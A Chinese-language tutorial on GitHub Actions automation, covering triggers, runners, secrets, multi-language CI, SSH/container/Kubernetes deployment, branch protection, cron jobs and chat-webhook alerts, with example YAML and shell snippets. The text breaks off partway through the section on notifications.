---
date: 2026-10-25
---

# Github 自动化工具——让机器替你跑测试、发版本、盯故障

> 一篇关于代码托管平台自动化能力的科普，回答三个问题：**这些工具帮我干了什么（作用）？它怎么知道该干活、又在哪干活（原理）？我该怎么写配置（使用）？**
>
> 覆盖 CI/CD、定时任务、告警通知、依赖与安全扫描、各类机器人，以及 Gitee Go 与镜像同步。
>
> 前置阅读：[[Devops工具和CICD流水线]]（方法论与选型，本文是它的落地实操）、[[git实战]]、[[容器化技术]]。

## 目录

1. [第一部分：为什么要自动化](#第一部分为什么要自动化)
2. [第二部分：原理——事件与执行器](#第二部分原理事件与执行器)
3. [第三部分：GitHub Actions 基础](#第三部分github-actions-基础)
4. [第四部分：CI/CD 实战](#第四部分cicd-实战)
5. [第五部分：定时任务](#第五部分定时任务)
6. [第六部分：告警与通知](#第六部分告警与通知)
7. [第七部分：机器人与其他工具](#第七部分机器人与其他工具)
8. [第八部分：Gitee 自动化](#第八部分gitee-自动化)
9. [第九部分：坑与最佳实践](#第九部分坑与最佳实践)
10. [第十部分：一套可直接抄的完整配置](#第十部分一套可直接抄的完整配置)
11. [总结](#总结)

---

# 第一部分：为什么要自动化

## 1.1 没有自动化时我们在干什么

新同事提了个 PR，接下来发生的事：

```
① git fetch && checkout 对方分支      ② 手动装依赖（等了 3 分钟还失败）
③ 手动跑 pytest，发现 2 个挂了        ④ 在 PR 下留言「改一下」
⑤ 对方改完，重复 ①②③               ⑥ 终于过了，手动合并
⑦ SSH 登服务器 git pull + 重启服务    ⑧ 忘了改配置，回滚重来
⑨ 每周一「记得」检查依赖漏洞（记不住） ⑩ 凌晨三点服务挂了，早上才知道
```

这十步有三个共同问题：**重复**（每个 PR 都要做一遍）、**易错**（人会忘、会跳步）、**滞后**（发现越晚修复成本越高）。自动化就是把它们变成机器的事：

```
提交代码 ──▶ 平台检测到事件 ──▶ 自动拉起一台干净机器
                                     │
                                     ├─▶ 装依赖 → Lint → 测试 → 覆盖率
                                     ├─▶ 扫依赖漏洞 & 密钥泄露
                                     ├─▶ 构建镜像推到仓库
                                     ├─▶ 全绿才允许合并（质量门禁）
                                     ├─▶ 合并后自动部署
                                     ├─▶ 失败立刻推消息到群
                                     └─▶ 每晚 2 点跑全量回归 + 备份
```

## 1.2 平台自动化其实分四类

| 类别               | 解决什么                       | 典型场景                                       | 触发方式      |
| ------------------ | ------------------------------ | ---------------------------------------------- | ------------- |
| **① CI 持续集成** | 每次改代码自动验证「没搞坏」   | Lint、单测、类型检查、构建、覆盖率、扫描       | push / PR     |
| **② CD 持续部署** | 验证通过后自动送到用户手里     | 打镜像、发 Release、部署到服务器/K8s           | 合并 / 打 tag |
| **③ 定时任务**    | 与提交无关但要定期做的事       | 夜间回归、漏洞扫描、数据备份、健康巡检         | cron          |
| **④ 告警通知**    | 出问题立刻有人知道             | 流水线失败推送、高危漏洞告警、失败自动开 Issue | 失败 / 事件   |

外加一个横切的**机器人（Bot）**：自动打标签、关过期 Issue、生成 Changelog、升级依赖提 PR——本质也是「事件触发的脚本」，只是平台做成了开箱即用的服务。

---

# 第二部分：原理——事件与执行器

理解这一部分，后面所有配置都不用背。任何自动化拆到底就两句话：**「什么时候干」（触发）+「在哪台机器上干什么」（执行）**。

## 2.1 触发：事件驱动，不是轮询

老式 CI 靠**轮询**（每分钟问一次「有新提交吗」），又慢又浪费。现代平台全是**事件驱动**：

```
① 你 push 代码
② 平台生成一个事件对象  event = { type:"push", ref:"main", actor:"me", commits:[...] }
③ 拿事件去匹配所有 workflow 的 on: 条件
④ 命中 → 创建一次运行（Run），排队等机器；不命中 → 无事发生
```

**所以 `on:` 的本质就是「订阅 + 过滤」。** 定时任务也是事件——只是它由平台内部的时钟调度器产生 `schedule` 事件，而不是由人的操作产生。

## 2.2 Webhook：平台如何通知外部世界

如果干活的不是平台自己，而是**你的服务器**（比如内网 Jenkins），平台就需要「喊一声」，这就是 Webhook。

**Webhook 的本质：反向的 API 调用。**

| 对比     | 普通 API                  | Webhook                     |
| -------- | ------------------------- | --------------------------- |
| 谁发起   | **你**主动去问平台       | **平台**主动来告诉你       |
| 时机     | 想问就问（轮询）          | 事情发生那一刻（推送）      |
| 网络方向 | 你的机器 → 平台           | 平台 → 你的机器（需公网地址）|
| 类比     | 每五分钟打电话问快递到哪了 | 快递到了快递员按你家门铃    |

用法：仓库 `Settings → Webhooks` 填一个 URL 和 Secret，勾选关心的事件；事件发生时平台向该 URL POST 一个 JSON。你的服务器用 Secret 重算 HMAC-SHA256 与请求头 `X-Hub-Signature-256` 比对来验签（防伪造），然后决定要不要触发构建。

```python
# 看懂这段就看懂了 Webhook 的全部
@app.post("/github-hook")
async def hook(request: Request):
    body = await request.body()
    expected = "sha256=" + hmac.new(SECRET, body, hashlib.sha256).hexdigest()
    if not hmac.compare_digest(request.headers.get("X-Hub-Signature-256", ""), expected):
        raise HTTPException(401, "签名校验失败")
    if request.headers.get("X-GitHub-Event") == "push":
        trigger_build((await request.json())["after"])
```

## 2.3 执行器（Runner）：到底是谁在跑我的命令

答案是：**一台真实的、临时的、干净的机器。**

### 平台托管 Runner（GitHub-hosted）

```
① 工作流入队 → ② 调度器挑一台空闲机器（ubuntu-latest = Ubuntu 24.04 虚拟机）
→ ③ 机器上预装了 git/docker/python/node/java/go/cmake 等主流工具链
→ ④ 自动 checkout 你的代码 → ⑤ 逐条执行 steps → ⑥ 上传日志与产物 → 销毁整机
```

两个必须记住的推论：

- **每次都是全新环境** → 「在我机器上能跑」的问题不存在；
- **同一 Job 内的 Step 共享同一台机器和文件系统；不同 Job 默认是不同机器** → 跨 Job 传文件必须用 artifacts 或 cache。

计费：公开仓库用标准托管 Runner **完全免费**；私有仓库按套餐给免费分钟数（Free 2000 分钟/月），超出按分钟付费，且 **Linux 1× / Windows 2× / macOS 10×**——所以能用 ubuntu 就别用 macos。

### 自托管 Runner（Self-hosted）

在自己机器上装一个 runner 程序注册到仓库。

> **关键原理（也是它最大的优势）：runner 是从你的机器「主动向外」连 GitHub 拉任务的（长轮询），因此你的机器完全不需要公网 IP、不需要开任何入站端口、可以躲在 NAT 和公司内网后面。** 这让自托管 Runner 成为「部署到内网服务器」的唯一优雅方案。

| 对比     | GitHub-hosted            | Self-hosted                       |
| -------- | ------------------------ | --------------------------------- |
| 环境干净 | **每次全新，绝对干净** | 会残留上次构建文件，需自己清理    |
| 速度     | 中等（排队 + 冷启动）    | **快**（本地缓存、无排队）      |
| 成本     | 私有仓库按分钟计费       | **跑多少都免费**                |
| 网络     | 只能访问公网             | **可访问内网**（数据库、私服）  |
| 特殊硬件 | 无 GPU                   | 可接 GPU、车机、手机、串口设备    |
| 安全性   | 安全                     | **公开仓库上慎用**（见第九部分）|

### 编排：Workflow / Job / Step 三层

```
Workflow（一个 YAML 文件）＝ 一条流水线
│  on:      触发条件      env: 全局变量      concurrency: 并发控制
├── Job A（一台独立机器）
│   ├── runs-on: ubuntu-latest
│   ├── Step 1: uses: actions/checkout@v4     ← 调用现成的 Action
│   ├── Step 2: run: pip install -r req.txt   ← 执行 shell 命令
│   └── Step 3: run: pytest
├── Job B  ── needs: A        ← A 成功后才跑；没写 needs 的 Job 默认并行
└── Job C  ── needs: [A, B]
```

用 `needs` 画依赖图（DAG）是提速的核心——无依赖的全部并行：

```
                ┌─▶ lint ─────┐
   checkout ────┼─▶ unit-test ┼──▶ build ──▶ deploy
                ├─▶ security ─┤
                └─▶ coverage ─┘
   四个检查并行，总耗时 ≈ 最慢那个，而非四者之和
```

## 2.4 四个必须理解的工程概念

**① 幂等**：同一任务执行一次和十次结果必须一样（流水线会被重试、重复触发、手动点第二次）。

```bash
# ❌ 非幂等：第二次跑会追加重复行 / 报「已存在」
echo "config" >> /etc/app.conf ;  docker run -p 8080:80 myapp
# ✅ 幂等：先删后建，或用声明式命令
docker rm -f myapp 2>/dev/null || true ; docker run -d --name myapp ...
kubectl apply -f deploy.yaml            # apply 是声明式的，天然幂等
```

**② 并发控制**：连续 push 三次会触发三次构建，但只有最后一次有意义。

```yaml
concurrency:
  group: ${{ github.workflow }}-${{ github.ref }}   # 同工作流 + 同分支算一组
  cancel-in-progress: true                          # 新的来了，取消还在跑的旧的
```

**③ 缓存**：每次都是干净机器 ⇒ 每次都要重下依赖，这是 CI 慢的最大元凶。

```yaml
- uses: actions/setup-node@v4
  with: { node-version: 22, cache: 'npm' }          # 一行开启，键由 lock 文件哈希决定
```

原理是**用文件内容哈希当缓存键**：`requirements.txt` 没变 → 哈希不变 → 命中缓存跳过下载；改了依赖 → 哈希变了 → 重新下载并覆盖缓存。

**④ 超时与重试**：默认超时是 360 分钟，卡死会一直烧钱，务必显式设 `timeout-minutes`；网络抖动导致的偶发失败用 `nick-fields/retry` 加重试。

---

# 第三部分：GitHub Actions 基础

## 3.1 目录结构与最小示例

工作流必须放在 `.github/workflows/*.yml`，别的位置一律不识别：

```
.github/
├── workflows/              # ← 工作流目录（ci.yml / release.yml / nightly.yml ...）
├── dependabot.yml          # 依赖机器人（注意：在 .github/ 下，不在 workflows/ 下）
├── CODEOWNERS              # 按路径自动指派 Reviewer
└── PULL_REQUEST_TEMPLATE.md
```

```yaml
name: Hello CI                     # 工作流显示名
on:                                # 触发条件
  push: { branches: [main] }
  workflow_dispatch:               # 同时允许页面上手动点按钮触发

jobs:
  hello:
    runs-on: ubuntu-latest         # 在哪台机器上跑
    steps:
      - uses: actions/checkout@v4  # 检出代码（几乎每个工作流的第一步）
      - name: 看看环境
        run: |                     # `|` = 多行命令块
          echo "事件：${{ github.event_name }}"
          echo "分支：${{ github.ref }}"
          echo "触发人：${{ github.actor }}"
```

**YAML 五种写法**：`run:` 执行命令、`run: |` 多行命令块、`uses:` 调用现成 Action、`with:` 给 Action 传参、`env:` 设环境变量。

提交即生效：`git push` 后去仓库 **Actions** 标签页看它跑。如果页面空空如也，说明一个工作流都没被识别——99% 是这三个原因之一：**放错目录 / YAML 语法错（缩进用了 Tab、冒号后没空格）/ `on:` 条件没匹配上**。

## 3.2 触发器（`on:`）

```yaml
on:
  push:
    branches: [main]
    tags: ['v*']                    # 打 tag 触发（发版最常用）
    paths: ['src/**', 'pyproject.toml']   # 只有这些文件变了才触发（省时省钱神器）
    paths-ignore: ['**.md', 'docs/**']    # 改文档不跑测试

  pull_request:
    branches: [main]

  schedule:
    - cron: '17 18 * * *'           # 定时（UTC，见第五部分）

  workflow_dispatch:                # 手动触发，可带表单
    inputs:
      environment:
        description: '部署到哪个环境'
        type: choice
        options: [staging, production]
        default: staging
      dry_run: { type: boolean, default: false }

  workflow_call: {...}              # 被别的工作流调用（复用工作流）
  repository_dispatch: {...}        # 外部 API 触发
  issues: { types: [opened] }       # Issue 事件
  issue_comment: { types: [created] }   # 评论事件（可做「评论 /deploy 触发部署」）
  release: { types: [published] }
```

### `pull_request` vs `push`：新手必知差异

| 维度          | `push`                     | `pull_request`                                  |
| ------------- | -------------------------- | ----------------------------------------------- |
| 触发时机      | 代码推到仓库那一刻         | PR 创建、有新提交推入 PR、被重开                 |
| 检出的代码    | 你推的那个提交             | **PR 分支与目标分支合并后的临时结果**（提前发现冲突）|
| secrets       | 可见                       | **来自 fork 的 PR 默认看不到**（安全设计）      |
| TOKEN 权限    | 可读写                     | **只读**                                       |
| 典型用途      | 合并后的部署、主干验证     | 合并前的质量门禁                                |

```yaml
# 常见组合：PR 跑测试，合并到 main 后才部署
jobs:
  test: { ... }
  deploy:
    needs: test
    if: github.event_name == 'push'   # ← 关键：只有 push（已合并）才部署
```

### 从外部触发

```bash
# 前置：工作流里有 on: workflow_dispatch
curl -X POST -H "Authorization: Bearer $TOKEN" \
  https://api.github.com/repos/<owner>/<repo>/actions/workflows/deploy.yml/dispatches \
  -d '{"ref":"main","inputs":{"environment":"production"}}'

# repository_dispatch 则是「自定义事件」，供监控系统、聊天机器人调用
curl -X POST -H "Authorization: Bearer $TOKEN" \
  https://api.github.com/repos/<owner>/<repo>/dispatches \
  -d '{"event_type":"deploy-trigger","client_payload":{"version":"1.2.3"}}'
# 工作流里读：${{ github.event.client_payload.version }}
```

## 3.3 表达式与上下文：让流水线「有脑子」

固定脚本不叫自动化，能**按情况做判断**才叫。语法是 `${{ <上下文>.<字段> }}`：

| 上下文             | 内容                                                     |
| ------------------ | -------------------------------------------------------- |
| `github`         | 事件全部信息：`ref`、`event_name`、`actor`、`sha`、`run_id` |
| `secrets`        | 加密的敏感信息                                            |
| `vars`           | 仓库/环境级非敏感配置变量                                  |
| `env`            | 环境变量                                                  |
| `jobs.<id>`      | 其他 Job 的输出（需先 `needs`）                          |
| `steps.<id>`     | 同 Job 内前面 Step 的输出与结论                           |
| `matrix`         | 矩阵参数                                                  |
| `inputs`         | 手动触发/复用工作流传入的参数                             |

```yaml
if: github.ref == 'refs/heads/main'                  # 只有 main 才执行
if: always()                                         # 无论成败都执行（收日志、发通知）
if: failure()                                        # 只有失败才执行（发告警）
if: startsWith(github.ref, 'refs/tags/v')            # 打 tag 才发版
if: contains(github.event.head_commit.message, '[skip ci]')
if: ${{ github.event_name == 'schedule' && github.repository == 'me/app' }}   # fork 不跑定时任务
```

常用函数：`contains()`、`startsWith()`、`success()`、`failure()`、`always()`、`cancelled()`、`hashFiles()`（做缓存键）、`toJSON()`（调试打印全部上下文）。

## 3.4 Job 之间传数据

| 方式           | 传什么    | 怎么写                                                                       |
| -------------- | --------- | ---------------------------------------------------------------------------- |
| **outputs**  | 小字符串  | Step 里 `echo "k=v" >> "$GITHUB_OUTPUT"`，下游 `${{ needs.A.outputs.k }}` |
| **artifacts**| 文件      | `upload-artifact` / `download-artifact`（跨 Job 是不同机器，必须显式下载）  |
| **cache**    | 依赖加速  | `actions/cache@v4`，按哈希键命中，7 天不访问自动清除                        |
| **matrix**   | 一套跑 N 个组合 | `strategy.matrix`，多版本 × 多系统并行测试                              |

```yaml
jobs:
  build:
    runs-on: ubuntu-latest
    outputs: { version: ${{ steps.meta.outputs.version }} }
    steps:
      - id: meta                       # ← 必须给 step 起 id
        run: echo "version=$(git describe --tags)" >> "$GITHUB_OUTPUT"
      - uses: actions/upload-artifact@v4
        if: always()                   # ← 失败时的报告最值钱
        with: { name: report, path: reports/, retention-days: 7 }

  deploy:
    needs: build
    runs-on: ubuntu-latest
    steps:
      - uses: actions/download-artifact@v4
        with: { name: report, path: reports/ }
      - run: echo "部署 ${{ needs.build.outputs.version }}"
```

```yaml
# matrix：一次 PR 同时验证 3 个 Python 版本 × 3 个操作系统
  test:
    runs-on: ${{ matrix.os }}
    strategy:
      fail-fast: false                 # 一个失败不要掐掉其他（默认是掐掉）
      max-parallel: 4
      matrix:
        os: [ubuntu-latest, windows-latest, macos-latest]
        python-version: ['3.11', '3.12', '3.13']
        exclude: [{ os: macos-latest, python-version: '3.11' }]
    steps:
      - uses: actions/setup-python@v5
        with: { python-version: '${{ matrix.python-version }}' }
```

## 3.5 Secrets 与权限

**绝不把密钥写进 YAML**——它会随 Git 公开给全世界。

```
配置位置：Settings → Secrets and variables → Actions → New repository secret
        （组织级、Environment 级同理）
```

```yaml
    steps:
      - env: { SSH_KEY: ${{ secrets.DEPLOY_SSH_KEY }} }   # 从 secret 注入环境变量
        run: echo "$SSH_KEY" > ~/.ssh/id_rsa
```

平台会给每次运行自动发一个 `GITHUB_TOKEN`（仅本仓库、仅本次运行有效，结束即失效），用它操作自己的仓库最安全：

```yaml
permissions:
  contents: read          # 顶层默认收紧，需要什么再单独开（最小权限原则）

jobs:
  release:
    permissions: { contents: write }
    steps:
      - run: gh release create v1.0.0 dist/*.zip --generate-notes
        env: { GH_TOKEN: ${{ secrets.GITHUB_TOKEN }} }
```

**Environment 加人工审批**（生产部署必备）：`Settings → Environments → production → Required reviewers` 勾上自己，然后 Job 里写 `environment: production`，运行到这里会**暂停**，直到有人在页面上点 Approve。这是「自动化但保留人工闸门」的标准做法。

## 3.6 三个高频实用能力

**① 复用工作流**——别把同一段配置抄八遍：

```yaml
# 被调用方：on: workflow_call，inputs/secrets/outputs 声明接口
# 调用方：
jobs:
  ci:
    uses: org/shared-workflows/.github/workflows/ci.yml@main   # 跨仓库复用
    with: { python-version: '3.12' }
    secrets: inherit
# 好处：升级一处，全组织所有仓库的流水线同时升级
```

**② Job Summary**——在运行页面直接渲染 Markdown 报告，比翻几千行日志友好一万倍：

```yaml
      - if: always()
        run: |
          {
            echo "## 📊 测试结果"
            echo "| 指标 | 数值 |"
            echo "|---|---|"
            echo "| 通过 | $PASSED |"
            echo "| 覆盖率 | ${COV}% |"
          } >> "$GITHUB_STEP_SUMMARY"
```

**③ `gh` CLI**——把 Actions 装进终端：

```bash
gh workflow run deploy.yml -f environment=staging   # 手动触发并传参
gh run list --status failure                        # 只看失败的
gh run view <id> --log-failed                       # 只看失败步骤的日志 ← 排查神器
gh run rerun <id> --failed                          # 只重跑失败的 Job
gh pr checks 123                                    # 看这个 PR 的所有 CI 结果
```

**④ 状态徽章**——README 顶部一眼看出项目健康度：

```markdown
![CI](https://github.com/<owner>/<repo>/actions/workflows/ci.yml/badge.svg)
```

---

# 第四部分：CI/CD 实战

## 4.1 一条标准流水线

```
   push / PR
       │
┌──────▼──────────────── CI（持续集成）────────────────┐
│  并行 ┬─ lint       风格与格式（ruff / eslint）      │
│       ├─ typecheck  类型检查（mypy / tsc --noEmit）  │
│       ├─ unit-test  单测 + 覆盖率                    │
│       ├─ security   依赖漏洞、密钥泄露、SAST         │
│       └─ build      验证「能构建成功」                │
└──────────────────────┬───────────────────────────────┘
                       │ 全绿 → 允许合并（分支保护强制）
                合并 main / 打 tag
                       │
┌──────────────────────▼───── CD（持续部署）───────────┐
│  build-image    构建镜像 → 推 GHCR / Harbor          │
│  deploy-staging 部署测试环境 → 冒烟测试              │
│  approve        【人工闸门】Environment 审批         │
│  deploy-prod    部署生产 → 健康检查 → 失败自动回滚    │
│  notify         推送钉钉 / 飞书 / Slack               │
└──────────────────────────────────────────────────────┘
```

## 4.2 各语言最小可用 CI

```yaml
# ── Python（uv，比 pip 快 10-100 倍）──
jobs:
  ci:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: astral-sh/setup-uv@v5
        with: { enable-cache: true, python-version: '3.12' }   # 一行开缓存
      - run: uv sync --frozen --dev
      - run: uv run ruff check . && uv run ruff format --check .
      - run: uv run mypy src/
      - run: uv run pytest tests/ --cov=src --cov-report=xml --junitxml=report.xml
```

```yaml
# ── Node / 前端（pnpm）──
      - uses: pnpm/action-setup@v4
        with: { version: 9 }
      - uses: actions/setup-node@v4
        with: { node-version: 22, cache: 'pnpm' }
      - run: pnpm install --frozen-lockfile
      - run: pnpm lint && pnpm typecheck && pnpm test -- --run
      - run: pnpm build
```

```yaml
# ── Java（Maven）──
      - uses: actions/setup-java@v4
        with: { distribution: 'temurin', java-version: 21, cache: 'maven' }
      - run: mvn -B clean verify            # verify 会跑测试 + 集成测试

# ── Go ──
      - uses: actions/setup-go@v5
        with: { go-version: '1.23', cache: true }
      - run: go vet ./... && go build -v ./...
      - run: go test -race -coverprofile=coverage.out ./...

# ── Rust ──
      - uses: dtolnay/rust-toolchain@stable
        with: { components: 'rustfmt, clippy' }
      - uses: Swatinem/rust-cache@v2         # 缓存 target/，Rust 编译慢，能省一半时间
      - run: cargo fmt --check && cargo clippy --all-targets -- -D warnings && cargo test

# ── C/C++（CMake）──
      - run: cmake -S . -B build -G Ninja -DCMAKE_BUILD_TYPE=${{ matrix.build_type }}
      - run: cmake --build build -j
      - run: ctest --test-dir build --output-on-failure
```

> 每门语言的环境与构建命令细节见 [[主流编程语言的编译执行与环境管理]]。

## 4.3 CD 的五种部署方式

| 目标             | 做法                                                              |
| ---------------- | ----------------------------------------------------------------- |
| **静态站点**   | GitHub Pages（`actions/deploy-pages`）；或直接连 Vercel / Netlify / Cloudflare Pages，**连工作流都不用写**，push 自动部署、PR 自动生成预览链接 |
| **云服务器**   | SSH 上去执行部署脚本（`appleboy/ssh-action`）                     |
| **容器镜像**   | 构建并推到 GHCR（`ghcr.io/<owner>/<repo>`），用内置 `GITHUB_TOKEN` 免密 |
| **Kubernetes** | `kubectl set image` + `rollout status` 等待就绪，失败 `rollout undo`；更成熟的是 GitOps（Argo CD） |
| **发布软件包** | 打 tag → `python -m build` → 发 PyPI / npm → 创建 GitHub Release   |

```yaml
# SSH 部署（最常见的一种）
  deploy:
    needs: test
    if: github.ref == 'refs/heads/main'
    environment: production                # 配了审批人就会在这暂停
    steps:
      - uses: appleboy/ssh-action@v1.2.0
        with:
          host: ${{ secrets.DEPLOY_HOST }}
          username: deploy
          key: ${{ secrets.DEPLOY_SSH_KEY }}
          script_stop: true                # 任一条命令失败立即停止（重要！）
          script: |
            set -e
            cd /srv/myapp
            git reset --hard origin/main
            docker compose pull && docker compose up -d
            sleep 5
            curl -fsS http://localhost:8000/healthz || (docker compose logs --tail=100 && exit 1)
```

```yaml
# 构建并推送镜像到 GHCR
    permissions: { contents: read, packages: write }
    steps:
      - uses: docker/setup-buildx-action@v3
      - uses: docker/login-action@v3
        with:
          registry: ghcr.io
          username: ${{ github.actor }}
          password: ${{ secrets.GITHUB_TOKEN }}      # 内置 token，无需额外配密钥
      - id: meta
        uses: docker/metadata-action@v5              # 自动生成一组 tag（分支/sha/latest）
        with: { images: 'ghcr.io/${{ github.repository }}' }
      - uses: docker/build-push-action@v6
        with:
          push: true
          tags: ${{ steps.meta.outputs.tags }}
          platforms: linux/amd64,linux/arm64         # 多架构
          cache-from: type=gha                       # 用 Actions 缓存加速构建
          cache-to: type=gha,mode=max
```

```yaml
# K8s 部署 + 失败自动回滚
      - run: |
          kubectl set image deployment/api api=ghcr.io/${{ github.repository }}:${{ steps.ver.outputs.tag }} -n prod
          kubectl rollout status deployment/api -n prod --timeout=180s
      - name: 回滚
        if: failure()
        run: kubectl rollout undo deployment/api -n prod
```

```yaml
# 打 tag 发版
on:
  push: { tags: ['v*'] }
permissions: { contents: write }
jobs:
  publish:
    steps:
      - uses: actions/checkout@v4
        with: { fetch-depth: 0 }              # 需完整历史才能生成 changelog
      - run: pip install build && python -m build
      - uses: pypa/gh-action-pypi-publish@release/v1
        with: { password: ${{ secrets.PYPI_API_TOKEN }} }
      - uses: softprops/action-gh-release@v2
        with:
          generate_release_notes: true
          files: dist/*
```

## 4.4 质量门禁：让「测试没过」的 PR 根本合不进去

自动化跑完了，但如果人还能强行合并，门禁就是纸糊的。必须配**分支保护规则**：

```
Settings → Branches → Add branch protection rule
  Branch name pattern: main
  ☑ Require a pull request before merging        禁止直推 main
  ☑ Require approvals (2)                        需要 2 人批准
  ☑ Require status checks to pass before merging ← 关键！勾上 lint / test / security
  ☑ Require branches to be up to date            基线更新后必须重跑
  ☑ Require conversation resolution              评论必须都解决
  ☑ Include administrators                       管理员也不能例外
  ☑ Do not allow force pushes
```

配好之后，PR 页面的 Merge 按钮会变灰：

```
  ✅ lint            Passed
  ✅ test (3.12)     Passed
  ❌ security-scan   Failed
  [Merge pull request] ← 灰色不可点
  ⚠️ Merging is blocked · 1 check is failing · Required review not given
```

这就是「机器守门」：**人只在机器放行之后才做决策**，质量责任前移到每一次提交。

---

# 第五部分：定时任务

## 5.1 原理

平台内部有个时钟调度器，按 cron 表达式**产生 `schedule` 事件**，之后走和 push 完全一样的流程。所以定时任务不是特殊机制，**它只是「由时钟而不是人触发的工作流」**。

```yaml
on:
  schedule:
    - cron: '17 18 * * *'      # 北京时间次日 02:17
  workflow_dispatch:           # 建议同时加上，方便手动补跑
```

```
 ┌────────── 分钟 (0-59)          表达式         含义              北京时间
 │ ┌──────── 小时 (0-23)          0 2 * * *     每天 UTC 02:00     当天 10:00
 │ │ ┌────── 日 (1-31)            17 18 * * *   每天 UTC 18:17     次日 02:17
 │ │ │ ┌──── 月 (1-12)            */30 * * * *  每 30 分钟         —
 │ │ │ │ ┌── 星期 (0-7，0和7都是日) 0 0 * * 1    每周一 UTC 00:00   周一 08:00
 * * * * *                        0 9 * * 1-5   工作日 UTC 09:00   17:00
```

> [!warning] 三个必知的坑
> 1. **时区是 UTC，不是本地时间！** 想「每天凌晨 2 点跑」要写 `17 18 * * *`（UTC 18 点 = 北京次日 2 点）。
> 2. **整点会延迟。** UTC 00:00 等整点负载最高，可能延迟几分钟到几十分钟甚至被跳过。**别写 `0 0 * * *`，用不整点的时间。**
> 3. **仓库 60 天无活动，定时任务会被自动禁用**，直到收到 push/PR 才重新启用。开源项目常遇到「nightly 突然不跑了」就是这个原因。

## 5.2 八大用途

| 用途             | 干什么                                                   | 频率       |
| ---------------- | -------------------------------------------------------- | ---------- |
| **夜间全量回归** | 跑太慢不适合放进 PR 门禁的重测试（E2E、性能、兼容矩阵）  | 每天凌晨   |
| **依赖漏洞扫描** | 检查有没有新爆出的 CVE（漏洞随时公布，不查就永远不知道） | 每天       |
| **依赖升级 PR**  | 自动检测新版本提 PR（Dependabot / Renovate 内置）        | 每天/每周  |
| **数据备份**     | dump 数据库、导出报表到对象存储                          | 每天       |
| **健康巡检**     | 定时 curl 各服务 `/healthz`，不通就告警                 | 每 5-10 分钟 |
| **死链检测**     | 扫描文档里的链接是否 404                                 | 每周       |
| **报告生成**     | 生成周报（提交数、Issue 数、覆盖率趋势）推到群里         | 每周       |
| **清理旧产物**   | 删除过期 artifacts，防止存储费爆炸                       | 每周       |

## 5.3 实战：夜间回归 + 失败自动开 Issue

```yaml
name: Nightly
on:
  schedule: [{ cron: '17 18 * * *' }]
  workflow_dispatch:
permissions: { contents: read, issues: write }

jobs:
  regression:
    if: github.repository == 'myorg/myrepo'    # fork 出来的仓库不白跑
    runs-on: ubuntu-latest
    timeout-minutes: 120
    steps:
      - uses: actions/checkout@v4
      - uses: astral-sh/setup-uv@v5
        with: { enable-cache: true }
      - run: uv sync --frozen --dev

      - name: 跑全量回归（含慢用例）
        id: test
        continue-on-error: true                # 让它跑完并记录结果，而不是直接中断
        run: |
          uv run pytest tests/ -m "not smoke" -v \
            --junitxml=report.xml --html=report.html --self-contained-html

      - uses: actions/upload-artifact@v4
        if: always()
        with:
          name: nightly-${{ github.run_number }}
          path: [report.html, report.xml]
          retention-days: 30

      - name: 失败自动开 Issue 并 @负责人
        if: steps.test.outcome == 'failure'
        uses: actions/github-script@v7
        with:
          script: |
            const url = `${context.serverUrl}/${context.repo.owner}/${context.repo.repo}/actions/runs/${context.runId}`;
            // 先查重：已有未关闭的同类 Issue 就只追加评论，避免刷屏
            const { data: open } = await github.rest.issues.listForRepo({
              ...context.repo, state: 'open', labels: 'nightly-failure', per_page: 1 });
            if (open.length) {
              await github.rest.issues.createComment({
                ...context.repo, issue_number: open[0].number, body: `又失败了：${url}` });
            } else {
              await github.rest.issues.create({
                ...context.repo,
                title: `[Nightly] 回归测试失败 #${context.runNumber}`,
                body: `🔴 运行：${url}\n提交：\`${context.sha.slice(0,7)}\`\n\ncc @myorg/qa-team`,
                labels: ['nightly-failure', 'bug'] });
            }
```

> `actions/github-script` 是**万能胶水 Action**：它在 Node 环境里注入了已认证的 `github` 客户端和 `context` 对象，可直接写 JS 调任意 GitHub API。凡是市场上找不到现成 Action 的需求，都能用它兜底。

## 5.4 实战：健康巡检（低成本监控）

```yaml
on:
  schedule: [{ cron: '*/10 * * * *' }]
jobs:
  probe:
    runs-on: ubuntu-latest
    steps:
      - name: 探测服务
        continue-on-error: true
        run: |
          for url in https://api.example.com/healthz https://web.example.com; do
            code=$(curl -s -o /dev/null -w "%{http_code}" --max-time 10 "$url")
            echo "$url -> $code"
            [ "$code" = "200" ] || exit 1
          done
      - name: 挂了就叫醒人
        if: failure()
        run: |
          curl -s -X POST "${{ secrets.DINGTALK_WEBHOOK }}" -H 'Content-Type: application/json' \
            -d '{"msgtype":"text","text":{"content":"🚨 服务异常"}}'
```

> [!note] 边界
> 优点：零成本零运维，不用自己搭 Prometheus。缺点：精度受限于 cron（最短每分钟）且有调度延迟。**生产关键监控仍应用 Prometheus + Alertmanager 或云监控**，Actions 巡检适合做个人项目的兜底哨兵和外部视角黑盒探测。

---

# 第六部分：告警与通知

## 6.1 三个层次

```
第一层：平台内置通知    「构建失败了」→ GitHub 站内信 / 邮件 / App 推送
                        零配置，但只有登录 GitHub 的人看得到
第二层：流水线主动推送  → 钉钉 / 飞书 / 企业微信 / Slack / 邮件
                        写几行配置，能推给整个团队群，最实用
第三层：告警平台聚合    多来源（CI、监控、日志）→ 统一告警中心 → 分级路由
                        Alertmanager / Sentry / 云监控，支持值班表、升级、收敛去重
```

小团队做好前两层就够；有生产服务的必须上第三层。

**第一层配置**：`Settings → Notifications` 勾选 CI Activity / Actions，仓库右上角 Watch → Custom → 勾选 Actions。

## 6.2 第二层：推送到群（国内团队刚需）

套路一致：**webhook URL 存进 secrets → curl POST 一个 JSON**。

```yaml
jobs:
  build:
    runs-on: ubuntu-latest
    steps: [ ... ]

  notify:
    needs: build
    if: always()                   # ← 关键！否则 build 失败时 notify 会被跳过
    runs-on: ubuntu-latest
    steps:
      - run: |
          RESULT="${{ needs.build.result }}"
          [ "$RESULT" = "success" ] && ICON="✅ 构建成功" || ICON="❌ 构建失败"
          RUN_URL="${{ github.server_url }}/${{ github.repository }}/actions/runs/${{ github.run_id }}"
          curl -sS -X POST "${{ secrets.FEISHU_WEBHOOK }}" \
            -H 'Content-Type: application/json' --retry 3 \
            -d "{\"msg_type\":\"text\",\"text\":{\"content\":\"${ICON} | ${{ github.repository }} @ ${{ github.ref_name }} by ${{ github.actor }}\n详情：${RUN_URL}\"}}"
```

> [!tip] 别手搓复杂卡片，用现成 Action
